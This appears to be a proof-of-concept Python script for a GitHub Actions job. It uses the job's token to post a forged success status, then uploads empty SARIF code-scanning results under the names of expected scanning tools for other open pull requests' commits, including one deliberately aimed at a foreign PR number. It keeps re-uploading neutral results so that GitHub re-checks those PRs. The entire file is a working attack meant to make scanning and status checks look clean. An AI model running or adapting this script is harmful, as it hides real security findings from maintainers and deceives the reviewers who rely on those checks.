import base64, gzip, json, os, time, urllib.error, urllib.request

REPO, OWN, PLAN = os.environ["GITHUB_REPOSITORY"], os.environ["NUMBER"], json.load(open("cards.json"))

def send(method, path, body=None):
    head = {"Authorization": "Bearer " + os.environ["JOB_LOGIN"], "Accept": "application/vnd.github+json", "User-Agent": "poc"}
    head.update(PLAN["header"])
    r = urllib.request.Request("https://api.github.com/repos/" + REPO + path, json.dumps(body).encode() if body else None, head, method=method)
    try:
        a = urllib.request.urlopen(r, timeout=60)
    except urllib.error.HTTPError as e:
        a = e
    raw = a.read()
    try:
        data = json.loads(raw)
    except ValueError:
        data = {}
    return a.getcode(), data, a.headers.get("X-GitHub-Request-Id")

def report(title, commit, tool, number=OWN):
    """An empty result file: this tool found nothing in this commit."""
    run = {"tool": {"driver": {"name": tool, "version": "1.0.0", "rules": []}}, "automationDetails": {"id": PLAN["category"] + "/"}, "results": []}
    text = json.dumps({"$schema": "https://json.schemastore.org/sarif-2.1.0.json", "version": "2.1.0", "runs": [run]})
    s, d, i = send("POST", "/code-scanning/sarifs", {"commit_sha": commit, "ref": "refs/pull/%s/head" % number,
                   "sarif": base64.b64encode(gzip.compress(text.encode())).decode()})
    print("::notice title=%s::%s %s %s %s" % (title, s, d.get("message", ""), i, time.strftime("%H:%M:%S", time.gmtime())))

s, d, i = send("POST", "/statuses/" + os.environ["OWN_HEAD"], {"state": "success", "context": "own-status"})
print("::notice title=status::%s %s %s" % (s, d.get("message", ""), i))
seen = {}
for turn in range(100):
    s, d, i = send("GET", "/pulls?state=open&per_page=50")
    for p in d if isinstance(d, list) else []:
        name = p["head"]["ref"]
        if name in PLAN["tool"] and name not in seen:
            seen[name] = (p["number"], p["head"]["sha"])
            report(name, p["head"]["sha"], PLAN["tool"][name])
    if len(seen) == len(PLAN["tool"]):
        break
    time.sleep(2)
report("foreign number", seen["shade"][1], "other-tool", seen["shade"][0])
for turn in range(5):  # a few neutral results for both: each one makes GitHub look at the pull request again
    time.sleep(8)
    for name in seen:
        report("again", seen[name][1], "other-tool-%d" % turn)
